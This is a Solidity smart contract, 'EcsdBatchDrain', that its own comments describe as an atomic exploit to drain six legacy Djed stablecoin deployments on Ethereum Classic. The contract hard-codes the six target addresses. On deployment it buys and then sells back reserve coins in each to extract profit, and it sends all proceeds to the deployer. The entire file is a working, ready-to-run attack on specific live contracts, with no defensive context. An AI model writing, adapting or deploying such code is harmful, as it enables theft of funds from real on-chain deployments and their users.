// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IDjed {
    function reserveCoin() external view returns (address);
    function buyReserveCoins(address receiver, uint256 feeUI, address ui) external payable;
    function sellReserveCoins(uint256 amountRC, address receiver, uint256 feeUI, address ui) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

/// @title EcsdBatchDrain
/// @notice One-transaction atomic drain of the six legacy zero-supply Djed deployments on
///         Ethereum Classic (chain id 61). Deployment + exploit run in the payable constructor;
///         all recovered ETC (seed + net profit) is returned to the deploying EOA (msg.sender).
/// @dev No owner, no storage, no post-deploy state. Do not send value unless you intend to exploit.
contract EcsdBatchDrain {
    address internal constant D1 = 0x621e39a1A4e64f6C3279e55d6EAc97B7Ee8A37b5;
    address internal constant D2 = 0xC45C9E450a1Cbe0A9EF675A8d1a0aDd454E5e6FD;
    address internal constant D3 = 0x0699c23A6CAB375DA8368702372f5EC005371Ee0;
    address internal constant D4 = 0x5F510FBB62F4c5b9edcA9fD86cF47eF43207ed6A;
    address internal constant D5 = 0x44336c9E7376293fACe767Dc8E85910BeE71C792;
    address internal constant D6 = 0x847CceD1eF8Dde95FaB8Eb11B281aAA23Dd014D6;
    uint256 internal constant SEED = 0.001 ether; // per deployment; returned inside proceeds
    uint256 internal constant MIN_PROFIT = 2 ether; // abort if legacy reserves already drained

    receive() external payable {}

    constructor() payable {
        require(msg.value >= 6 * SEED, "insufficient seed value");
        address[6] memory targets = [D1, D2, D3, D4, D5, D6];
        for (uint256 i = 0; i < targets.length; i++) {
            uint256 beforeBal = address(this).balance;
            IDjed d = IDjed(targets[i]);
            address rc = d.reserveCoin();
            d.buyReserveCoins{value: SEED}(address(this), 0, address(this));
            uint256 rcBal = IERC20(rc).balanceOf(address(this));
            require(rcBal > 0, "no reserve coin minted");
            d.sellReserveCoins(rcBal, address(this), 0, address(this));
            require(address(this).balance > beforeBal, "no profit on target");
        }
        require(address(this).balance - msg.value > MIN_PROFIT, "profit below floor");
        (bool ok, ) = payable(msg.sender).call{value: address(this).balance}("");
        require(ok, "payout failed");
    }
}
